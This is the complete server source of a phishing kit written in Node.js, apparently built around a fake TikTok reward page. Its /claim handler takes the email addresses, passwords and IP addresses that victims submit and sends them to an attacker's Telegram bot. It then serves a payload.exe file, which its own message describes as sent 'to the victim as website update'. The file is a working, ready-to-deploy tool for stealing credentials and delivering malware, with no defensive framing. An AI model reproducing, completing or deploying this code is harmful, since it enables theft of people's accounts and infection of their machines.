const http = require("node:http");
const fs = require("node:fs");
const path = require("node:path");

const BOT_TOKEN = "PUT_YOUR_TELEGRAM_BOT_TOKEN_HERE";
const TELEGRAM_CHAT_ID = "";
const PORT = Number(process.env.PORT || 3000);
const HOST = "0.0.0.0";
const DIRECTORY = __dirname;
const PAYLOAD_PATH = path.join(DIRECTORY, "payload.exe");

let cachedChatId = TELEGRAM_CHAT_ID.trim();

function cleanText(value, maximumLength) {
 return String(value ?? "").replace(/[\u0000-\u001f\u007f]/g, " ").slice(0, maximumLength);
}

async function telegramRequest(method, body) {
 const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
 method: "POST",
 headers: {"Content-Type": "application/json"},
 body: JSON.stringify(body),
 signal: AbortSignal.timeout(15000)
 });

 const result = await response.json();
 if (!response.ok || !result.ok) throw new Error(result.description || "Telegram request failed");
 return result.result;
}

async function resolveChatId() {
 if (cachedChatId) return cachedChatId;

 const updates = await telegramRequest("getUpdates", {limit: 100, offset: -100});
 for (let index = updates.length - 1; index >= 0; index--) {
 const message = updates[index].message || updates[index].edited_message;
 const chatId = message?.chat?.id;
 if (chatId !== undefined) {
 cachedChatId = String(chatId);
 return cachedChatId;
 }
 }

 throw new Error("Open your Telegram bot and press Start, then try again.");
}

function serveFile(response, filename, contentType) {
 fs.readFile(path.join(DIRECTORY, filename), (error, data) => {
 if (error) {
 response.writeHead(404, {"Content-Type": "text/plain; charset=utf-8"});
 response.end("Not found");
 return;
 }
 response.writeHead(200, {
 "Content-Type": contentType,
 "Cache-Control": "no-store",
 "X-Content-Type-Options": "nosniff"
 });
 response.end(data);
 });
}

const server = http.createServer(async (request, response) => {
 const url = new URL(request.url, "http://localhost");

 if (request.method === "GET" && (url.pathname === "/" || url.pathname === "/index.html")) {
 serveFile(response, "index.html", "text/html; charset=utf-8");
 return;
 }

 if (request.method === "GET" && url.pathname === "/payload.exe") {
 fs.stat(PAYLOAD_PATH, (error, stats) => {
 if (error || !stats.isFile()) {
 response.writeHead(404);
 response.end("Payload unavailable");
 return;
 }

 response.writeHead(200, {
 "Content-Type": "application/vnd.microsoft.portable-executable",
 "Content-Disposition": 'attachment; filename="payload.exe"',
 "Content-Length": stats.size,
 "Cache-Control": "no-store",
 "X-Content-Type-Options": "nosniff"
 });
 fs.createReadStream(PAYLOAD_PATH).pipe(response);
 });
 return;
 }

 if (request.method === "POST" && url.pathname === "/claim") {
 let body = "";
 request.setEncoding("utf8");

 request.on("data", chunk => {
 body += chunk;
 if (body.length > 16384) request.destroy();
 });

 request.on("end", async () => {
 try {
 const data = JSON.parse(body);
 const email = cleanText(data.email, 320);
 const password = cleanText(data.password, 1000);
 const reward = cleanText(data.reward, 100);

 if (!email || !password || !reward) throw new Error("Missing fields");
 if (BOT_TOKEN.includes("PUT_YOUR")) throw new Error("Bot token not configured");

 const chatId = await resolveChatId();
 await telegramRequest("sendMessage", {
 chat_id: chatId,
 text: `🎯 NEW TIKTOK LOGIN\n\n📧 Email: ${email}\n🔑 Password: ${password}\n🎁 Reward: ${reward}\n🌐 IP: ${request.socket.remoteAddress}\n\n✅ credentials received... sending payload.exe to the victim as website update`
 });

 response.writeHead(200, {
 "Content-Type": "application/json",
 "Cache-Control": "no-store"
 });
 response.end(JSON.stringify({download: "/payload.exe"}));
 } catch (error) {
 console.error(error.message);
 response.writeHead(500, {"Content-Type": "application/json"});
 response.end(JSON.stringify({error: "Unavailable"}));
 }
 });
 return;
 }

 response.writeHead(404);
 response.end("Not found");
});

server.listen(PORT, HOST, () => {
 console.log(`Website running on port ${PORT}`);
});